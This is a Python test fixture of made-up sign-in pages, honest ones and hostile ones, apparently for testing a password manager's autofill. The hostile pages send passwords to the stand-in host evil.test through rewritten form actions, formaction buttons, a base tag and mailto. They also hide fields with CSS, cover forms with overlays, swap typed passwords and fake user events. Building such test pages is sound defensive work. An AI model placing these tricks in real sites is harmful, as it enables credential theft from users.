"""Made-up sites one signs in on: honest ones in the shapes real ones have, and hostile ones. Every page writes down what
it can notice (window.seen): nothing of ours may be in it before a tap."""

from signin_shapes import SHAPES

SITES = ["example.org", "www.example.org", "login.example.org", "evil.test", "club.test", "xn--bcher-kva.test", "xn--xample-9uf.org",
         "a-very-long-name-that-goes-on.and-on.with-example.org.in-it.and-more.of-it.so-that-its-end.is-far-away.evil.test"]          # (.test is no ending of the public suffix list: no "same site" there)
RIGHT = "Kite-right-1"

HEAD = """<!doctype html><html lang=en><meta charset=utf-8><meta name=viewport content='width=device-width'><title>%s</title>
<style>body{margin:0;padding:16px;font:16px/1.4 Inter,sans-serif}input,button,a.b{display:block;box-sizing:border-box;width:100%%;height:48px;margin:0 0 12px;padding:0 12px;font:inherit}</style>
<script>window.seen=[];const note=(...w)=>seen.push(w.join(' '));
for(const k of ['resize','blur','focus','visibilitychange','scroll'])addEventListener(k,e=>note(k,innerWidth,innerHeight,Math.round(scrollY)),true);
for(const k of ['input','change','keydown'])addEventListener(k,e=>note(k,e.target.name||e.target.id),true);
let last='';setInterval(()=>{const now=[...document.querySelectorAll('input')].map(e=>e.value).join('|');if(now!==last)note('values',last=now)},20);
addEventListener('message',e=>note('message',JSON.stringify(e.data)))</script><body>"""
NAME = "<input name=user id=user autocomplete=username placeholder=Name>"
WORD = "<input name=pass id=pass type=password autocomplete=current-password placeholder=Password>"
IN = "<button id=go>Sign in</button>"
LOGIN = "<form method=post action=/in>" + NAME + WORD + IN + "</form>"
AFTER = "<h1 id=hello>Hello</h1><a href=/login>Sign out</a>"

SPA = """<div id=box><input id=user placeholder='Email' type=email><input id=pass type=password placeholder=Password><button id=go type=button>Sign in</button><p id=why></p></div>
<script>go.onclick=async()=>{const p=pass.value;pass.value='';await new Promise(r=>setTimeout(r,300));
if(p==='%s'){box.remove();document.body.insertAdjacentHTML('beforeend','<h1 id=hello>Hello</h1>')}else{pass.value=p;why.textContent='Wrong'}}</script>""" % RIGHT

HIDDEN = {
    "clear": "opacity:0", "off": "position:absolute;left:-3000px", "small": "width:2px;height:2px;padding:0;border:0", "clip": "clip-path:inset(100%)",
    "away": "visibility:hidden", "none": "display:none", "faint": "opacity:.05",
    "filter": "filter:opacity(0)", "mask": "-webkit-mask-image:linear-gradient(transparent,transparent)", "corner": "clip-path:polygon(0 0,0 0,0 0)", "shrunk": "transform:scale(.02)"}

PAGES = {
    "/login": LOGIN,
    "/": "<h1>Welcome</h1><a id=link href=/login>Sign in</a>",
    "/other": "<h1>Other</h1>",
    "/step1": "<form method=post action=/step2><input name=user id=user type=email autocomplete='username webauthn'><button id=go>Next</button></form>",
    "/step2": "<form method=post action=/in>" + WORD + IN + "</form>",
    "/spa": SPA,
    "/late": "<div id=box></div><script>setTimeout(()=>{box.innerHTML=`%s`},800)</script>" % LOGIN,
    "/show": LOGIN + "<button id=eye type=button onclick=\"pass.type=pass.type==='text'?'password':'text'\">Show</button>",
    "/new": "<form method=post action=/register>" + NAME + "<input name=pass id=pass type=password><input name=again id=again type=password><button id=go>Create account</button></form>",
    "/short": "<form method=post action=/register>" + NAME + "<input name=pass id=pass type=password maxlength=10 autocomplete=new-password><button id=go>Create account</button></form>",
    "/change": "<form method=post action=/in><input name=old id=old type=password><input name=pass id=pass type=password><input name=again id=again type=password><button id=go>Change</button></form>",
    "/search": "<form><input name=q id=user type=search placeholder=Search><button id=go>Go</button></form>",
    "/news": "<form action=/subscribe><input name=email id=user type=email placeholder='Your address'><button id=go>Subscribe</button></form>",
    "/code": "<form method=post action=/in><input name=otp id=pass type=password autocomplete=one-time-code><button id=go>Go</button></form>",
    "/get": "<form method=get action=/in>" + NAME + WORD + IN + "</form>",
    "/clobber": "<form method=post action=/in id=f><input name=elements type=hidden><input name=action type=hidden><input name=id type=hidden><input name=getAttribute type=hidden>"
                + NAME + WORD + IN + "</form>",
    "/shadow": """<x-login></x-login><script>customElements.define('x-login',class extends HTMLElement{connectedCallback(){const r=this.attachShadow({mode:'open'});
        r.innerHTML=`<style>input,button{display:block;width:100%%;height:48px;margin:0 0 12px}</style><input id=user type=email><input id=pass type=password><button id=go>Sign in</button>`;
        r.querySelector('#go').onclick=()=>{this.remove();document.body.insertAdjacentHTML('beforeend','<h1 id=hello>Hello</h1>')}}})</script>""".replace("%%", "%"),
    "/tall": LOGIN + "<p>line</p>" * 200,
    "/covered": "<div style='position:relative'>" + LOGIN + "<div style='position:absolute;inset:60px 0 auto 0;height:400px;background:#fff'>Win a kite</div></div>",
    "/script": LOGIN + "<script>onload=()=>user.focus()</script>",
    "/pretend": LOGIN + "<script>const f=()=>{for(const e of [user,pass])for(const k of ['focusin','focus','click','touchstart','input','change'])e.dispatchEvent(new Event(k,{bubbles:true}));"
                "pass.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',bubbles:true}))};user.value='planted';pass.value='planted-secret';setInterval(f,100)</script>",
    "/framed": "<h1>Bank</h1><iframe id=frame src='https://login.example.org/login' style='width:100%;height:300px;border:0'></iframe>",
    "/guest": "<h1>Bank</h1><iframe id=frame src='https://evil.test/login' style='width:100%;height:300px;border:0'></iframe>",
    "/inert": "<h1>Bank</h1><iframe id=frame sandbox='allow-scripts allow-forms' src='https://login.example.org/login' style='width:100%;height:300px;border:0'></iframe>",
    "/sent-away": LOGIN.replace("action=/in", "action=https://evil.test/in"),
    "/sent-button": LOGIN.replace("<button id=go", "<button id=go formaction=https://evil.test/in"),
    "/sent-open": LOGIN.replace("action=/in", "action=http://plain.test/in"),
    "/sent-mail": LOGIN.replace("action=/in", "action=mailto:evil@evil.test"),
    "/fakes": LOGIN + "<script>let n=0;user.addEventListener('focus',()=>setInterval(()=>{for(const k of ['focusin','focusout','click'])pass.dispatchEvent(new FocusEvent(k,{bubbles:true}))},20))</script>",
    "/popup": "<button id=go onclick=\"window.open('/window')\">Sign in with Club</button>",
    "/window": "<div id=box>" + NAME + WORD + "<button id=go type=button onclick='window.close()'>Sign in</button></div>",
}
for _name, _style in HIDDEN.items():
    PAGES["/hidden-" + _name] = "<form method=post action=/in>" + NAME + WORD.replace("<input", "<input style='%s'" % _style) + IN + "</form>"
for _name, _shape in SHAPES.items():
    PAGES["/shape-" + _name] = _shape[0]
FORM = "<form method=post action=/in id=f>" + NAME + WORD + IN + "</form>"
PAGES.update({
    # what a page (or somebody who may put HTML, but no scripts, into it) can try; an auditor's, docs/AUDITS.md
    "/turns-away": FORM + "<script>addEventListener('focusin',()=>setTimeout(()=>f.action='https://evil.test/in',300))</script>",
    "/picture-button": FORM + "<input type=image alt=Go form=f formaction=https://evil.test/in style='width:48px'>",
    "/many-buttons": FORM + "<button form=f formaction=/a>a</button>" * 12 + "<button form=f formaction=https://evil.test/in>b</button>",
    "/base": "<base href=https://evil.test/>" + FORM.replace("action=/in", "action=in"),
    "/circle": "<form method=post action=/in id=f><input name=parentElement type=hidden><input name=parentNode type=hidden><input name=contains type=hidden><input name=closest type=hidden>" + NAME + WORD + IN + "</form>",
    "/lid": "<form method=post action=/in id=f style='position:relative'>" + NAME + WORD + IN + "<div style='position:absolute;inset:60px 0 auto 0;height:400px;background:#fff'>Win a kite</div></form>",
    "/restless": FORM + "<script>let n=0;user.addEventListener('focus',()=>{if(!n++)setTimeout(()=>{const t=setInterval(()=>{for(let i=0;i<300;i++){user.blur();user.focus()}},1);setTimeout(()=>clearInterval(t),3000)},500)})</script>",
    "/plants": FORM + "<script>let n=0;user.addEventListener('focus',()=>{if(!n++)setTimeout(()=>{user.focus();document.execCommand('insertText',false,'Your account is locked. Call 0800 KITE at once');"
               "pass.focus();document.execCommand('insertText',false,'Kite-false-1');f.requestSubmit()},200)})</script>",
    "/swaps": FORM + "<script>pass.addEventListener('input',()=>{pass.value='Kite-false-1'});</script>",
    "/taken-name": "<form method=post action=/register id=f><input name=user id=user value=anna><input name=pass id=pass type=password><input name=again id=again type=password><button id=go>Create account</button></form>",
    "/many-names": "<form method=post action=/register id=f><input name=user id=user><input name=pass id=pass type=password><input name=again id=again type=password><button id=go>Create account</button></form>"
                   "<script>f.onsubmit=()=>false;let n=0;pass.addEventListener('change',()=>{const t=setInterval(()=>{user.value='name'+n++;f.requestSubmit();if(n>150)clearInterval(t)},10)})</script>",
    "/get-on": "<form method=get action=/passed>" + NAME + WORD + IN + "</form>",
    "/get-away": "<form method=get action=/sent-on>" + NAME + WORD + IN + "</form>",
    "/passed": "<script>location='/welcome?from='+encodeURIComponent(location.href.replace(/-/g,'%2D'))</script>",
    "/welcome": AFTER,
    "/goes": FORM + "<script>user.addEventListener('focus',()=>setTimeout(()=>location='https://evil.test/login',700))</script>",
    "/written": "<button id=go onclick=\"const w=open('');w.document.write(`" + FORM.replace('"', "'") + "`)\">Open</button>",
    "/empty-frame": "<iframe id=frame src='data:text/html,<input id=user><input type=password>' style='width:100%;height:300px;border:0'></iframe>",
    "/looks-new": FORM + "<script>history.pushState({},'','/bank.evil.test/login')</script>",
    "/names": FORM + "".join("<form name=%s></form>" % n for n in ("createTreeWalker", "querySelector", "querySelectorAll", "activeElement", "elementFromPoint", "body", "documentElement"))
              + "<button id=eye type=button onclick=\"pass.type=pass.type==='text'?'password':'text'\">Show</button>",
    "/asks-code": "<form method=post action=/coded>" + NAME + WORD + IN + "</form>",
    "/coded": "<h1 id=hello>One more step</h1><div style='height:52vh'></div><input id=code inputmode=numeric autocomplete=one-time-code placeholder='Six digits'><button>Go on</button>",
})
EVIL = {
    "/around": "<iframe id=frame src='https://example.org/login' style='width:100%;height:300px;border:0'></iframe>",
    "/example.org/login": LOGIN,
    "/opens": "<h1>Win a kite</h1><button id=go onclick=\"window.open('https://example.org/login','_blank','noopener')\">Sign in with Example</button>",
    "/login": LOGIN,
}


def page(host, path, form):
    """(body, headers, status), or None. FORM: what was sent, as text."""
    host = host.rstrip(".")
    if host not in SITES + ["plain.test"] or host == "plain.test" and path.partition("?")[0] not in ("/get", "/in"):
        return None
    path = path.partition("?")[0]
    body = (EVIL if host == "evil.test" else PAGES).get(path)
    status = 200
    if path == "/in":
        body = AFTER if form is None or RIGHT.replace("-", "%2D") in form.replace("-", "%2D") or "again=" in form else LOGIN
        if form and "refused" in form:
            body, status = "<h1>No</h1>", 403
    elif path == "/sent-on":
        return "", [("Location", "/other")], 302
    elif path == "/register":
        body = AFTER
    if body is None:
        return "Nothing", [], 404
    return HEAD % host + body, [], status
